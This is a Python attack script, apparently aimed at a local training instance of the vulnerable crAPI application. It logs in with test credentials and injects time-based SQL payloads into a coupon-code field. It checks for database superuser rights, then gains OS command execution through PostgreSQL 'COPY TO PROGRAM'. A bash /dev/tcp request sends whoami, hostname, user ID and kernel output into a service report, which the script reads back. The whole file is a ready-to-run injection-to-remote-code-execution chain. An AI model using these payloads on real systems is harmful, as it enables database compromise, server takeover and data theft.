import json, time, urllib.request, urllib.error
BASE = "http://127.0.0.1:8888"
def post(path, body, token=None, timeout=25):
    h = {"Content-Type": "application/json", "Accept": "application/json"}
    if token: h["Authorization"] = "Bearer " + token
    req = urllib.request.Request(BASE + path, data=json.dumps(body).encode(), headers=h, method="POST")
    t0 = time.time()
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r: return r.status, r.read().decode(), time.time() - t0
    except urllib.error.HTTPError as e: return e.code, e.read().decode(), time.time() - t0
def get(path, token):
    req = urllib.request.Request(BASE + path, headers={"Authorization": "Bearer " + token})
    with urllib.request.urlopen(req, timeout=15) as r: return json.loads(r.read().decode())
s, b, _ = post("/identity/api/auth/login", {"email": "teste@teste.com", "password": "!123Qwerty"})
token = json.loads(b)["token"]
print("login:", s)
code_baseline = "NOPE"
code_sqli = "NOPE'||(SELECT pg_sleep(3))||'"
code_superuser = "TRAC075'||(SELECT CASE WHEN ((SELECT usesuper FROM pg_user WHERE usename=current_user) IS TRUE) THEN pg_sleep(2)::text ELSE '' END)||'"
code_rce = "TRAC075'; COPY (SELECT '') TO PROGRAM 'sleep 3';--"
for name, code in [("baseline", code_baseline), ("sqli sleep 3", code_sqli), ("superuser check", code_superuser), ("RCE sleep 3", code_rce)]:
    s, b, dt = post("/workshop/api/shop/apply_coupon", {"coupon_code": code, "amount": 75}, token)
    print(f"{name:16s} -> status={s} time={dt:.2f}s body={b[:100]}")
path = "/workshop/api/mechanic/receive_report?mechanic_code=TRAC_JHN&problem_details=WHOAMI_$(whoami)_HOST_$(hostname)_UID_$(id -u)_USER_$(id -un)_KERNEL_$(uname -r)&vin=38P7L684B48030329"
cmd = "bash -c 'exec 3<>/dev/tcp/crapi-web/80; printf \"GET " + path + " HTTP/1.0\\r\\nHost: crapi-web\\r\\n\\r\\n\" >&3; cat <&3>/dev/null'"
sql = "TRAC075'; COPY (SELECT '') TO PROGRAM '" + cmd.replace("'", "''") + "';--"
s, b, dt = post("/workshop/api/shop/apply_coupon", {"coupon_code": sql, "amount": 75}, token)
print("whoami RCE ->", s, f"{dt:.2f}s")
time.sleep(1)
data = get("/workshop/api/merchant/service_requests/38P7L684B48030329", token)
hits = [x for x in data.get("service_requests", []) if "WHOAMI_" in (x.get("problem_details") or "")]
for x in hits: print("REPORT", x["id"], "->", x["problem_details"])
